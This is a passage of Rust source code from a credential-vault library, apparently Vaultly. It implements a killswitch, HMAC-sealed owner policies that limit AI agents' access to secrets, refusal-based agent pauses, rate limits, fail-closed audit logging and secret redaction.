    /// re-opens with [`reopen_after_killswitch`](Self::reopen_after_killswitch).
    ///
    /// Errors when the marker cannot be created: then no other process is
    /// stopped, and the caller must not report an active killswitch. The
    /// returned step reports the OS keychain deletion.
    pub fn kill(&mut self, ctx: &CallerContext) -> Result<KillStep> {
        self.wipe_session();
        if let Err(e) = self.store.set_killed() {
            self.audit(
                "KILL_FAILED",
                &format!("🚨 Killswitch marker could not be written: {e}"),
                ctx,
            );
            return Err(e);
        }
        // The marker already stops every operation; this ends the approvals
        // themselves. `reopen_after_killswitch` repeats it, so a failure here
        // cannot let one survive.
        if let Err(e) = self.void_approvals() {
            eprintln!("⚠ Vaultly: approvals could not be ended yet: {e}");
        }
        let keychain = if self.manages_keychain {
            match crate::keychain::delete_from_keychain_result() {
                Ok(()) => KillStep::Done,
                Err(crate::keychain::KeychainError::Absent) => KillStep::Absent,
                // An inert custom store (no VAULTLY_ALLOW_KEYCHAIN) never
                // reads the credential store: nothing there unlocks it.
                Err(crate::keychain::KeychainError::Unavailable)
                    if crate::keychain::keychain_inert() =>
                {
                    KillStep::Skipped
                }
                Err(e) => KillStep::Failed(e.to_string()),
            }
        } else {
            KillStep::Skipped
        };
        let keychain_detail = match &keychain {
            KillStep::Done => "keychain cleared".to_string(),
            KillStep::Absent => "no keychain entry".to_string(),
            KillStep::Skipped => "keychain untouched".to_string(),
            KillStep::Failed(e) => format!("keychain clear FAILED: {e}"),
        };
        self.audit(
            "KILL",
            &format!("🚨 Killswitch activated — vault locked, {keychain_detail}"),
            ctx,
        );
        Ok(keychain)
    }

    /// Load agent policies from the `VAULTLY_AGENT_POLICY` env var (a path to
    /// a JSON policy file). The file can only *narrow* the owner's policy
    /// (see [`load_policy_restrictions_from_env`](Self::load_policy_restrictions_from_env)):
    /// whoever controls a process environment is not necessarily the owner,
    /// so grants come only from the sealed `agent-policy.json`.
    pub fn load_policy_from_env(&mut self) -> Result<usize> {
        self.load_policy_restrictions_from_env()
    }

    /// Load `VAULTLY_AGENT_POLICY` as a narrow-only overlay: an entry can
    /// remove operations, vaults or sync destinations from the owner's grant
    /// for that agent, never add to it. Returns the number of entries, or `0`
    /// when the variable is unset or empty.
    pub fn load_policy_restrictions_from_env(&mut self) -> Result<usize> {
        let path = match std::env::var("VAULTLY_AGENT_POLICY").ok() {
            Some(p) if !p.trim().is_empty() => p,
            _ => return Ok(0),
        };
        self.policy.load_restrictions(path.trim())
    }

    fn owner_policy_path(&self) -> PathBuf {
        self.store.owner_policy_path()
    }

    /// Load owner-managed agent policies from `agent-policy.json` in the
    /// vault directory. This is the documented human grant mechanism: the
    /// owner writes per-agent operation allowlists with `vaultly policy
    /// grant` (e.g. granting `run` to an agent scoped to one vault).
    ///
    /// Grants are authenticated: the file must carry a seal
    /// (`agent-policy.json.mac`, an HMAC keyed from the vault key) written by
    /// the owner's `policy grant`/`revoke`/`seal`. The seal is verified once
    /// the vault is unlocked; until then, and for an unsealed file, the file
    /// can only narrow the built-in default. A seal that does not match
    /// denies every agent operation. The file is re-checked before agent
    /// operations, so edits and revocations reach long-running servers.
    ///
    /// Returns the number of entries in the file, or `0` when it is absent.
    /// Fails on a malformed, symlinked or group/other-writable file (the mode
    /// check only defends against other local users; the seal is what stops
    /// a process running as the owner).
    pub fn load_default_policy_file(&mut self) -> Result<usize> {
        self.owner_policy.enabled = true;
        let path = self.owner_policy_path();
        if std::fs::symlink_metadata(&path).is_err() {
            self.owner_policy.snapshot = Some((None, None));
            self.owner_policy.status = Some(OwnerPolicyStatus::Absent);
            self.owner_policy.warnings.clear();
            self.policy.clear_owner_policies();
            return Ok(0);
        }
        crate::policy::check_policy_file_safety(&path)?;
        let bytes = std::fs::read(&path)?;
        let count = crate::policy::parse_policy_bytes(&bytes, &path.display().to_string())?.len();
        self.reload_owner_policy();
        if let Some(OwnerPolicyStatus::Invalid(reason)) = &self.owner_policy.status {
            return Err(VaultError::Policy(reason.clone()));
        }
        Ok(count)
    }

    /// Integrity state of the owner policy file.
    pub fn owner_policy_status(&self) -> OwnerPolicyStatus {
        self.owner_policy
            .status
            .clone()
            .unwrap_or(OwnerPolicyStatus::Absent)
    }

    /// A warning for agents and the owner when the owner policy is not in
    /// force as written (unsealed or invalid), else `None`.
    pub fn owner_policy_warning(&self) -> Option<String> {
        match self.owner_policy_status() {
            OwnerPolicyStatus::Unsealed => Some(
                "agent-policy.json is not sealed, so it can only narrow the built-in default agent policy (its grants are ignored). The owner must run: VAULTLY_HUMAN_MODE=1 vaultly policy seal".to_string(),
            ),
            OwnerPolicyStatus::Invalid(reason) => Some(reason),
            _ => None,
        }
    }

    /// Findings in the owner policy file that do not invalidate it: named
    /// entries without `allowed_vaults` (loaded with no vaults).
    pub fn policy_load_warnings(&self) -> Vec<String> {
        self.owner_policy.warnings.clone()
    }

    /// Re-read the owner policy file when it changed on disk (agent callers
    /// only; cheap: one small read). Fails closed.
    fn refresh_owner_policy(&mut self) {
        if !self.owner_policy.enabled {
            return;
        }
        self.refresh_pauses();
        let path = self.owner_policy_path();
        let current = (
            std::fs::read(&path).ok(),
            std::fs::read_to_string(crate::policy::policy_mac_path(&path)).ok(),
        );
        if self.owner_policy.snapshot.as_ref() != Some(&current) {
            self.reload_owner_policy();
        }
    }

    fn refresh_pauses(&mut self) {
        let pauses = crate::pause::pauses(self.store.dir(), self.now());
        self.policy.set_pauses(pauses.map_err(|e| e.to_string()));
    }

    /// Agents that are paused after repeated refusals, or were in the last
    /// days. An agent learns about itself only.
    pub fn pauses(&self, ctx: &CallerContext) -> Result<Vec<crate::pause::Pause>> {
        let mut pauses = crate::pause::pauses(self.store.dir(), self.now())?;
        pauses.retain(|p| !ctx.is_agent() || Some(&p.agent) == ctx.agent_name.as_ref());
        Ok(pauses)
    }

    /// Owner-only: end the pause of `agent` (`*`: of every agent) and forget
    /// its refusals. Returns whether there was a pause, also one that is over.
    pub fn end_pause(&mut self, ctx: &CallerContext, agent: &str) -> Result<bool> {
        self.owner_only(ctx, "end a pause")?;
        crate::pause::resume(self.store.dir(), agent, self.now())
    }

    /// Count a refused call. The one that is too many pauses the agent.
    fn count_refusal(&mut self, ctx: &CallerContext) -> Result<()> {
        if !self.owner_policy.enabled || !self.policy.counts_refusals(ctx) {
            return Ok(());
        }
        let agent = ctx.agent_name.as_deref().unwrap_or("unknown");
        let Some(until) = crate::pause::count_refusal(self.store.dir(), agent, self.now())? else {
            return Ok(());
        };
        self.refresh_pauses();
        self.op_vault = None;
        self.audit_required(
            "AGENT_PAUSED",
            &format!(
                "refusals={} until={}",
                crate::pause::REFUSALS,
                until.to_rfc3339_opts(chrono::SecondsFormat::Secs, true)
            ),
            ctx,
        )
    }

    /// (Re)load the owner policy file and apply it according to its seal.
    fn reload_owner_policy(&mut self) {
        if !self.owner_policy.enabled {
            return;
        }
        let path = self.owner_policy_path();
        let mac_path = crate::policy::policy_mac_path(&path);
        let bytes = std::fs::read(&path).ok();
        let mac = std::fs::read_to_string(&mac_path).ok();
        self.owner_policy.snapshot = Some((bytes.clone(), mac.clone()));
        let invalid = |reason: String| {
            OwnerPolicyStatus::Invalid(format!(
                "🚫 Agent operations are disabled: {reason}. The owner must fix the file and run: VAULTLY_HUMAN_MODE=1 vaultly policy seal"
            ))
        };
        self.owner_policy.warnings = bytes
            .as_deref()
            .and_then(|b| crate::policy::parse_policy_bytes_report(b, "").ok())
            .map(|(_, missing)| {
                missing
                    .iter()
                    .map(|name| crate::policy::missing_allowed_vaults_warning(name))
                    .collect()
            })
            .unwrap_or_default();
        let status = match bytes {
            None if std::fs::symlink_metadata(&path).is_err() => {
                self.policy.clear_owner_policies();
                OwnerPolicyStatus::Absent
            }
            None => invalid(format!("'{}' could not be read", path.display())),
            Some(bytes) => match crate::policy::check_policy_file_safety(&path).and_then(|_| {
                crate::policy::parse_policy_bytes_report(&bytes, &path.display().to_string())
            }) {
                Err(e) => invalid(e.to_string()),
                Ok((mut parsed, missing)) => match (mac, self.key.as_deref()) {
                    (None, _) => {
                        self.policy.set_owner_restrictions(parsed);
                        OwnerPolicyStatus::Unsealed
                    }
                    (Some(_), None) => {
                        self.policy.set_owner_restrictions(parsed);
                        OwnerPolicyStatus::Pending
                    }
                    (Some(mac), Some(key)) => {
                        if crate::policy::verify_owner_mac(
                            key,
                            crate::policy::POLICY_MAC_PURPOSE,
                            &bytes,
                            &mac,
                        ) {
                            // Grants never come from an omitted scope.
                            crate::policy::apply_missing_allowed_vaults(&mut parsed, &missing);
                            self.policy.set_owner_policies(parsed);
                            OwnerPolicyStatus::Sealed
                        } else {
                            invalid(format!(
                                "the seal of '{}' does not match its contents (edited outside `vaultly policy`, or sealed for another vault store)",
                                path.display()
                            ))
                        }
                    }
                },
            },
        };
        if let OwnerPolicyStatus::Invalid(reason) = &status {
            self.policy.deny_all_agents(reason.clone());
        }
        self.owner_policy.status = Some(status);
    }

    /// Owner-only: edit `agent-policy.json` under its lock and re-seal it with
    /// the vault key. `f` receives the current policy object (empty when the
    /// file is absent) and may change it; the result is validated before it
    /// is written. Front ends must only call this for a verified human (the
    /// CLI requires human mode and the master password typed at a terminal).
    pub fn update_owner_policy<T>(
        &mut self,
        f: impl FnOnce(&mut serde_json::Map<String, Value>) -> Result<T>,
    ) -> Result<T> {
        self.write_owner_policy(true, f)
    }

    /// Owner-only: seal the policy file as it is on disk, edits made outside
    /// Vaultly included. Returns the number of agent entries.
    pub fn seal_owner_policy(&mut self) -> Result<usize> {
        self.write_owner_policy(false, |agents| Ok(agents.len()))
    }

    /// With `sealed_only`, a file changed outside Vaultly is refused: writing
    /// a new seal would turn that edit into the owner's grant unseen.
    fn write_owner_policy<T>(
        &mut self,
        sealed_only: bool,
        f: impl FnOnce(&mut serde_json::Map<String, Value>) -> Result<T>,
    ) -> Result<T> {
        let key = self.require_unlocked_copy()?;
        let path = self.owner_policy_path();
        let out = crate::policy::with_policy_lock(&path, || {
            let mut agents = crate::policy::load_policy_object(&path)?;
            if sealed_only && path.exists() {
                let bytes = fs::read(&path)?;
                let sealed =
                    fs::read_to_string(crate::policy::policy_mac_path(&path)).is_ok_and(|mac| {
                        crate::policy::verify_owner_mac(
                            &key,
                            crate::policy::POLICY_MAC_PURPOSE,
                            &bytes,
                            &mac,
                        )
                    });
                if !sealed {
                    return Err(VaultError::Policy(format!(
                        "'{}' was edited outside Vaultly, so nothing was changed. Read it (`vaultly policy list`), correct it, and accept it with `VAULTLY_HUMAN_MODE=1 vaultly policy seal`; then run this again",
                        path.display()
                    )));
                }
            }
            let out = f(&mut agents)?;
            let bytes = crate::policy::policy_object_bytes(&agents)?;
            crate::policy::parse_policy_bytes(&bytes, &path.display().to_string())?;
            crate::policy::write_private_atomic(&path, &bytes)?;
            let mac = crate::policy::owner_mac(&key, crate::policy::POLICY_MAC_PURPOSE, &bytes);
            crate::policy::write_private_atomic(
                &crate::policy::policy_mac_path(&path),
                mac.as_bytes(),
            )?;
            Ok(out)
        })?;
        self.owner_policy.enabled = true;
        self.reload_owner_policy();
        Ok(out)
    }

    /// What `f` would do to the owner policy, without writing anything:
    /// the entries before and after.
    pub fn preview_owner_policy(
        &self,
        f: impl FnOnce(&mut serde_json::Map<String, Value>) -> Result<()>,
    ) -> Result<(
        Vec<crate::policy::AgentPolicy>,
        Vec<crate::policy::AgentPolicy>,
    )> {
        let path = self.owner_policy_path();
        let mut agents = crate::policy::load_policy_object(&path)?;
        let parse = |agents: &serde_json::Map<String, Value>| {
            let bytes = crate::policy::policy_object_bytes(agents)?;
            crate::policy::parse_policy_bytes(&bytes, &path.display().to_string())
        };
        let before = parse(&agents)?;
        f(&mut agents)?;
        Ok((before, parse(&agents)?))
    }

    /// Problems in the owner policy file that loading it does not report:
    /// entries no caller has, names that do not exist, grants without
    /// effect, and grants wider than they need to be.
    pub fn review_policy(&mut self, ctx: &CallerContext) -> Result<Vec<crate::review::Finding>> {
        self.owner_only(ctx, "review the policy file")?;
        let path = self.owner_policy_path();
        let raw = match fs::read(&path) {
            Ok(raw) => raw,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Vec::new()),
            Err(e) => return Err(e.into()),
        };
        let label = path.display().to_string();
        let (agents, unscoped) = crate::policy::parse_policy_bytes_report(&raw, &label)?;
        let vaults = self.list_vaults(ctx)?;
        let targets = self.store.load_deployment_targets()?;
        Ok(crate::review::review(
            &agents,
            &unscoped,
            &crate::review::Known {
                identities: &crate::policy::configured_agent_identities(self.store.dir()),
                vaults: &vaults,
                targets: &targets,
                now: self.now(),
            },
        ))
    }

    /// HMAC of `data` keyed from the vault key (purpose-separated). Only a
    /// process that unlocked the vault can produce one; front ends use it to
    /// bind owner artifacts (approval tokens) to this store.
    pub fn owner_mac(&mut self, purpose: &str, data: &[u8]) -> Result<String> {
        let key = self.require_unlocked_copy()?;
        Ok(crate::policy::owner_mac(&key, purpose, data))
    }

    /// Constant-time check of a MAC from [`owner_mac`](Self::owner_mac).
    pub fn verify_owner_mac(&mut self, purpose: &str, data: &[u8], mac: &str) -> Result<bool> {
        let key = self.require_unlocked_copy()?;
        Ok(crate::policy::verify_owner_mac(&key, purpose, data, mac))
    }

    /// Replace the agent policy set programmatically (tests and embedders).
    /// Every previously set entry is dropped; `*` falls back to the built-in
    /// default unless `agents` defines it. The owner's sealed file, when
    /// loaded, is re-applied on its next change.
    pub fn set_agent_policies<I: IntoIterator<Item = crate::policy::AgentPolicy>>(
        &mut self,
        agents: I,
    ) {
        self.policy.set_agents(agents);
    }

    /// Persist the agent rate-limit window in the store directory, so every
    /// short-lived process (the agent-mode CLI) shares one budget per agent.
    pub fn persist_rate_limits(&mut self) {
        self.policy
            .set_rate_limit_state_dir(self.store.dir().to_path_buf());
    }

    /// Agent-safe snapshot of the effective agent policies: names, op
    /// allowlists, vault/role scopes — never secret values. The array loads
    /// back as a policy file.
    pub fn policy_info(&self) -> serde_json::Value {
        serde_json::to_value(self.policy.policy_summaries())
            .unwrap_or_else(|_| serde_json::Value::Array(Vec::new()))
    }

    /// Read-only policy query for metadata tools that need to filter a
    /// pre-existing list (targets, audit lines) without performing an op.
    /// Never consumes rate-limit budget.
    pub fn policy_allows(&self, ctx: &CallerContext, op: Operation, vault: &str) -> bool {
        self.policy.authorize(ctx, op, vault).is_ok()
    }

    /// Central gate applied at the start of every operation: refuse when a
    /// killswitch is set, enforce idle auto-lock, check policy, and charge
    /// the caller's rate limit.
    fn op(&mut self, ctx: &CallerContext, op: Operation, vault: &str) -> Result<()> {
        self.gate(ctx, op, vault)?;
        if let Err(e) = self.policy.charge(ctx) {
            return Err(self.audit_denial(ctx, op, vault, e));
        }
        Ok(())
    }

    /// [`op`](Self::op) without the rate-limit charge, for a second check
    /// inside an operation that has already been charged.
    fn gate(&mut self, ctx: &CallerContext, op: Operation, vault: &str) -> Result<()> {
        self.enter(ctx, vault)?;
        if let Err(e) = self.authorize_step(ctx, op, vault) {
            return Err(self.audit_denial(ctx, op, vault, e));
        }
        self.op_vault = Some(vault.to_string());
        Ok(())
    }

    fn is_agent(ctx: &CallerContext) -> bool {
        ctx.is_agent()
    }

    /// Audit a policy or rate-limit denial (agents only), throttled to one
    /// entry per (agent, operation, vault) per minute and 30 entries per
    /// minute overall; suppressed denials are counted in the next entry.
    /// Returns the error to give the caller: the denial itself, or, when its
    /// DENY entry cannot be written, an `Audit` error naming both (fail
    /// closed: the failure is never swallowed).
    fn audit_denial(
        &mut self,
        ctx: &CallerContext,
        op: Operation,
        vault: &str,
        error: VaultError,
    ) -> VaultError {
        if !Self::is_agent(ctx) {
            return error;
        }
        self.last_denial = self.describe_denial(ctx, op, vault, &error);
        if matches!(error, VaultError::Policy(_)) {
            if let Err(e) = self.count_refusal(ctx) {
                return VaultError::Audit(format!(
                    "{error} (and the refusal could not be counted: {e})"
                ));
            }
        }
        let agent = ctx.agent_name.as_deref().unwrap_or("unknown");
        let now = Instant::now();
        let window = Duration::from_secs(60);
        self.deny_audit
            .retain(|_, at| now.duration_since(*at) < window);
        let throttle_key = format!("{agent}\u{0}{}\u{0}{vault}", op.as_str());
        if self.deny_audit.contains_key(&throttle_key) || self.deny_audit.len() >= 30 {
            self.deny_suppressed += 1;
            return error;
        }
        let kind = match error {
            VaultError::RateLimit(_) => "rate_limit",
            _ => "policy_denied",
        };
        let suppressed = self.deny_suppressed;
        let reason: String = error.to_string().chars().take(300).collect();
        self.op_vault = crate::policy::is_canonical_vault_name(vault).then(|| vault.to_string());
        match self.audit_required(
            "DENY",
            &format!(
                "op={} vault={} kind={kind} suppressed_since_last={suppressed} reason={reason}",
                op.as_str(),
                vault
            ),
            ctx,
        ) {
            Ok(()) => {
                // Throttle only entries that were actually written.
                self.deny_audit.insert(throttle_key, now);
                self.deny_suppressed = 0;
                error
            }
            Err(audit_error) => VaultError::Audit(format!(
                "{error} (and the denial could not be recorded: {audit_error})"
            )),
        }
    }

    /// Write-ahead audit for a state-changing operation: the attributed
    /// entry is written before `mutate` runs, and the operation is refused
    /// when it cannot be written (fail closed). A failed mutation adds an
    /// `<ACTION>_FAILED` entry. Nothing fails after the mutation succeeded,
    /// so a caller never sees an error for a change that happened.
    fn audited_mutation<T>(
        &mut self,
        action: &str,
        detail: &str,
        ctx: &CallerContext,
        mutate: impl FnOnce(&mut Self) -> Result<T>,
    ) -> Result<T> {
        self.audit_required(action, detail, ctx)?;
        let out = mutate(self);
        if let Err(e) = &out {
            let reason: String = e.to_string().chars().take(200).collect();
            self.audit(
                &format!("{action}_FAILED"),
                &format!("{detail} error={reason}"),
                ctx,
            );
        }
        out
    }

    /// [`audited_mutation`](Self::audited_mutation) for operations whose
    /// `false` result means "nothing to change": that outcome is recorded
    /// as `<ACTION>_RESULT ... changed=false`.
    fn audited_change(
        &mut self,
        action: &str,
        detail: &str,
        ctx: &CallerContext,
        mutate: impl FnOnce(&mut Self) -> Result<bool>,
    ) -> Result<bool> {
        let changed = self.audited_mutation(action, detail, ctx, mutate)?;
        if !changed {
            self.audit(
                &format!("{action}_RESULT"),
                &format!("{detail} changed=false"),
                ctx,
            );
        }
        Ok(changed)
    }

    /// Owner policy `forbid_global_key`: refuse an agent's Cloudflare
    /// request, deploy or exec when the vault holds no scoped
    /// `CLOUDFLARE_API_TOKEN`, so only the user-level global API key and
    /// email could authenticate it. The refusal is audited as a denial.
    fn reject_forbidden_global_key(
        &mut self,
        vault_name: &str,
        secrets: &Map<String, Value>,
        ctx: &CallerContext,
    ) -> Result<()> {
        let has_token = secrets
            .get("CLOUDFLARE_API_TOKEN")
            .and_then(Value::as_str)
            .is_some();
        if has_token || !self.policy.forbids_global_key(ctx) {
            return Ok(());
        }
        let agent = ctx.agent_name.as_deref().unwrap_or("unknown");
        let error = VaultError::Policy(format!(
            "🚫 Permission denied: the owner policy forbids agent '{agent}' the Cloudflare global API key (forbid_global_key), and vault '{vault_name}' has no scoped CLOUDFLARE_API_TOKEN. The owner can add one with: VAULTLY_HUMAN_MODE=1 vaultly add {vault_name} CLOUDFLARE_API_TOKEN"
        ));
        Err(self.audit_denial(ctx, Operation::CfApi, vault_name, error))
    }

    /// Charge one protocol error of an agent front end (malformed JSON-RPC,
    /// unknown method or tool, invalid params, unknown resource) to the
    /// caller's rate limit, so probing the protocol surface costs the same
    /// budget as tool calls, and audit it. Audit entries are throttled to one
    /// per error kind per minute (30 kinds overall); the next entry counts
    /// the suppressed ones. `kind` must be a fixed label, never agent input.
    /// `Err(RateLimit)` once the budget is spent.
    pub fn charge_protocol_error(&mut self, ctx: &CallerContext, kind: &str) -> Result<()> {
        let charged = self.policy.charge(ctx);
        let now = Instant::now();
        let window = Duration::from_secs(60);
        self.deny_audit
            .retain(|_, at| now.duration_since(*at) < window);
        let agent = ctx.agent_name.as_deref().unwrap_or("unknown");
        let throttle_key = format!("{agent}\u{0}protocol\u{0}{kind}");
        if self.deny_audit.contains_key(&throttle_key) || self.deny_audit.len() >= 30 {
            self.protocol_suppressed += 1;
        } else {
            let suppressed = self.protocol_suppressed;
            self.op_vault = None;
            // Fail closed (1.10): an unrecorded protocol error is an error,
            // and the throttle starts only once the entry is written.
            self.audit_required(
                "MCP_PROTOCOL_ERROR",
                &format!(
                    "kind={kind} rate_limited={} suppressed_since_last={suppressed}",
                    charged.is_err()
                ),
                ctx,
            )?;
            self.protocol_suppressed = 0;
            self.deny_audit.insert(throttle_key, now);
        }
        charged
    }

    /// Auto-lock: wipe the key if idle longer than the configured threshold.
    fn enforce_auto_lock(&mut self) {
        if self.idle_expired() {
            self.expire_key();
        }
    }

    fn require_unlocked(&mut self) -> Result<&[u8]> {
        let expired = self
            .unlocked_at
            .map(|at| at.elapsed() > self.session_ttl)
            .unwrap_or(false);

        let unlocked = self.key.is_some() && !expired;

        if !unlocked {
            let was_unlocked = self.unlocked_at.is_some();
            if expired {
                // Zero the key on TTL expiry instead of leaving it in memory.
                self.expire_key();
            }
            return Err(if was_unlocked {
                VaultError::SessionExpired
            } else {
                VaultError::Locked
            });
        }
        // `vaultly passwd` in another process re-keys the store under this
        // session: the old key must never be used again, above all for a
        // write that creates a new vault (it would be encrypted under a key
        // no password derives any more). The store re-checks under its lock.
        let current = match self.key.as_ref() {
            Some(key) => self.store.key_is_current(key)?,
            None => false,
        };
        if !current {
            self.zero_key();
            return Err(VaultError::StaleKey);
        }
        Ok(self.key.as_ref().ok_or(VaultError::Locked)?)
    }

    /// Borrow-unlocked key copy wrapped in `Zeroizing` so each call-site copy
    /// is wiped when it drops. Store calls take `&[u8]` via deref coercion.
    fn require_unlocked_copy(&mut self) -> Result<Zeroizing<Vec<u8>>> {
        Ok(Zeroizing::new(self.require_unlocked()?.to_vec()))
    }

    /// Snapshot every stored credential value — current, version history and
    /// trash — plus any master-password copy this process holds, for the MCP
    /// response redactor. Fails closed: `Err` when the session is locked or
    /// any vault file cannot be listed or decrypted, so callers never redact
    /// against a silently partial set. An external rekey (the session key no
    /// longer matches the config verifier) locks the session instead of
    /// leaving a stale key in place. The one exception is the operation that
    /// crossed the session deadline: the set captured at expiry is returned
    /// once so its response is still scrubbed. Internal redaction input only;
    /// never serialized.
    pub fn all_secret_values(&mut self) -> Result<Vec<Zeroizing<String>>> {
        let timed_out = self.key.is_some()
            && self
                .unlocked_at
                .map(|at| at.elapsed() > self.session_ttl)
                .unwrap_or(false);
        if timed_out {
            self.expire_key();
        }
        if self.key.is_none() {
            if let Some(set) = self.expired_scrub_set.take() {
                return Ok(set.iter().map(|v| Zeroizing::new(v.clone())).collect());
            }
        }
        // `require_unlocked` already wipes a stale key (5.13); here that
        // is reported as a lock so the redactor fails closed.
        let key = match self.require_unlocked_copy() {
            Ok(key) => key,
            Err(VaultError::StaleKey) => {
                self.audit(
                    "LOCK",
                    "Vault locked: the master password changed outside this session",
                    CallerContext::owner(),
                );
                return Err(VaultError::Locked);
            }
            Err(e) => return Err(e),
        };
        self.expired_scrub_set = None;
        let config = self.store.load_config()?;
        if !config.verify_key(&key) {
            self.zero_key();
            self.audit(
                "LOCK",
                "Vault locked: the master password changed outside this session",
                CallerContext::owner(),
            );
            return Err(VaultError::Locked);
        }
        let mut values = self.store.all_value_strings(&key)?;
        values.extend(crate::master_password::redaction_values());
        Ok(values)
    }

    /// Values of every vault, history and trash included, under the in-memory
    /// key (no lock checks). Skips what it cannot read: where that would show
    /// a value to an agent, use [`redaction_values`](Self::redaction_values).
    fn collect_secret_values(&self) -> Vec<String> {
        let Some(key) = self.key.as_ref() else {
            return Vec::new();
        };
        let mut values = Vec::new();
        for vault in self.store.list_vaults() {
            if let Ok(secrets) = self.store.get_secrets(&vault, key) {
                values.extend(
                    secrets
                        .values()
                        .filter_map(Value::as_str)
                        .map(str::to_owned),
                );
            }
            values.extend(self.store.sidecar_values(&vault, key).unwrap_or_default());
        }
        values
    }

    /// Fail-closed redaction set for front ends without MCP's final boundary
    /// (the agent-mode CLI): every current, history and trash value of every
    /// vault plus any master-password copy. Errors when the store is locked
    /// or any vault, history or trash file cannot be decoded, so a caller can
    /// refuse to print instead of printing unscrubbed output.
    pub fn redaction_values(&mut self) -> Result<Zeroizing<Vec<String>>> {
        let key = self.require_unlocked_copy()?;
        let mut values = Vec::new();
        for vault in self.store.try_list_vaults()? {
            let secrets = self.store.get_secrets(&vault, &key)?;
            values.extend(
                secrets
                    .values()
                    .filter_map(Value::as_str)
                    .map(str::to_owned),
            );
            values.extend(self.store.sidecar_values(&vault, &key)?);
        }
        values.extend(
            crate::master_password::redaction_values()
                .into_iter()
                .map(|v| v.to_string()),
        );
        Ok(Zeroizing::new(values))
    }

    fn zero_key(&mut self) {
        if let Some(mut key) = self.key.take() {
            key.zeroize(); // wipe the key buffer before dropping
        }
        self.unlocked_at = None;
    }

    // ─── Vault Operations ─────────────────────────────────

    /// Vault names the caller may list: every vault for humans; for agents,
    /// only vaults their policy allows `list` on (and an error when they may
    /// not list at all). Charged once to the rate limit.
    pub fn list_vaults(&mut self, ctx: &CallerContext) -> Result<Vec<String>> {
        self.op_vault = None;
        if self.store.is_killed() {
            self.wipe_session();
            return Err(Self::killswitch_error());
        }
        self.enforce_auto_lock();
        self.last_activity = Instant::now();
        if Self::is_agent(ctx) {
            self.refresh_owner_policy();
        }
        if let Err(e) = self
            .policy
            .authorize_listing(ctx)
            .and_then(|_| self.policy.charge(ctx))
        {
            return Err(self.audit_denial(ctx, Operation::List, "*", e));
        }
        let vaults: Vec<String> = self
            .store
            .try_list_vaults()?
            .into_iter()
            .filter(|v| self.policy.authorize(ctx, Operation::List, v).is_ok())
            .collect();
        self.audit("LIST_VAULTS", &format!("{} vaults", vaults.len()), ctx);
        Ok(vaults)
    }

    /// Whether audit lines without a `vault` field (store-wide events and
    /// legacy lines) must be hidden from this caller: true for agents whose
    /// policy names specific vaults.
    pub fn caller_is_vault_scoped(&self, ctx: &CallerContext) -> bool {
        self.policy.is_vault_scoped(ctx)
    }

    /// Audit lines (newest last) the caller may see, filtered by equality on
    /// the structured `vault` field: agents see only lines about vaults they
    /// may list (plus store-wide lines when their vault access is unscoped).
    /// Optional filters: exact vault, caller kind, and a lower bound on the
    /// timestamp. The newest matching lines are kept (see
    /// [`select_recent_audit_lines`](Self::select_recent_audit_lines)).
    pub fn audit_lines_for(
        &mut self,
        ctx: &CallerContext,
        lines: usize,
        vault: Option<&str>,
        caller: Option<&str>,
        after: Option<chrono::DateTime<chrono::Utc>>,
        all_generations: bool,
    ) -> Result<Vec<String>> {
        let restrict = Self::is_agent(ctx);
        let visible = if restrict {
            Some(self.list_vaults(ctx)?)
        } else {
            None
        };
        // An agent's vault filter must name a vault it may list, so the
        // filter cannot probe for vaults outside its scope.
        if let (Some(visible), Some(v)) = (&visible, vault) {
            if !visible.iter().any(|name| name == v) {
                return Err(VaultError::Policy(
                    "The vault filter must be the exact name of a vault you may list.".into(),
                ));
            }
        }
        let scoped = self.caller_is_vault_scoped(ctx);
        let all = if all_generations {
            self.read_all_audit_lines()
        } else {
            self.get_audit_log(10_000)
        };
        Ok(Self::select_recent_audit_lines(all, lines, |j| {
            let entry_vault = j.get("vault").and_then(|v| v.as_str());
            if let Some(visible) = &visible {
                match entry_vault {
                    Some(v) if !visible.iter().any(|name| name == v) => return false,
                    None if scoped => return false,
                    _ => {}
                }
            }
            if vault.is_some() && entry_vault != vault {
                return false;
            }
            if let Some(c) = caller {
                if j.get("caller").and_then(|x| x.as_str()) != Some(c) {
                    return false;
                }
            }
            if let Some(a) = after {
                let at = j
                    .get("ts")
                    .and_then(|x| x.as_str())
                    .and_then(|ts| chrono::DateTime::parse_from_rfc3339(ts).ok());
                match at {
                    Some(t) if t.with_timezone(&chrono::Utc) >= a => {}
                    _ => return false,
                }
            }
            true
        }))
    }
    /// Agent-safe: which vaults hold Cloudflare credentials, and how they
    /// authenticate. Inspects key NAMES only — never secret values.
    pub fn list_cf_accounts(&mut self, ctx: &CallerContext) -> Result<Vec<CfAccountInfo>> {
        let mut accounts = Vec::new();
        // One charged listing; the per-vault checks below are side-effect
        // free, so a rate-limit error surfaces here instead of silently
        // dropping vaults from the result.
        for vault in self.list_vaults(ctx)? {
            // Skip vaults this agent isn't allowed to read keys from, so a
            // scoped agent still gets a usable (filtered) account list.
            if self
                .policy
                .authorize(ctx, Operation::ReadKeys, &vault)
                .is_err()
            {
                continue;
            }
            let keys = match self
                .require_unlocked_copy()
                .and_then(|key| self.store.list_keys(&vault, &key))
            {
                Ok(k) => k,
                Err(_) => continue,
            };
            let has_token = keys.iter().any(|k| k == "CLOUDFLARE_API_TOKEN");
            let has_email = keys.iter().any(|k| k == "CLOUDFLARE_EMAIL");
            let has_key = keys.iter().any(|k| k == "CLOUDFLARE_API_KEY");
            let has_account_id = keys.iter().any(|k| k == "CLOUDFLARE_ACCOUNT_ID");
            if !has_token && !has_email && !has_key && !has_account_id {
                continue;
            }
            let auth = if has_token {
                "token".to_string()
            } else if has_email && has_key {
                "email+key".to_string()
            } else {
                "partial".to_string()
            };
            // The label is authenticated with the vault's ciphertext.
            let label = self
                .require_unlocked_copy()
                .and_then(|key| self.store.get_vault_label(&vault, &key))
                .unwrap_or(None);
            let may = |op| self.policy.authorize(ctx, op, &vault).is_ok();
            let (cf_api, cf_write, deploy) = (
                may(Operation::CfApi),
                may(Operation::CfWrite),
                may(Operation::Deploy),
            );
            accounts.push(CfAccountInfo {
                vault,
                auth,
                has_account_id,
                label,
                cf_api,
                cf_write,
                deploy,
            });
        }
        accounts.sort_by(|a, b| a.vault.cmp(&b.vault));
        self.op_vault = None;
        self.audit(
            "CF_ACCOUNTS",
            &format!("{} Cloudflare accounts", accounts.len()),
            ctx,
        );
        Ok(accounts)
    }
    /// Live health for every Cloudflare account the current agent may use.
    /// Verifies each token/credential against the Cloudflare API. Agent-safe —
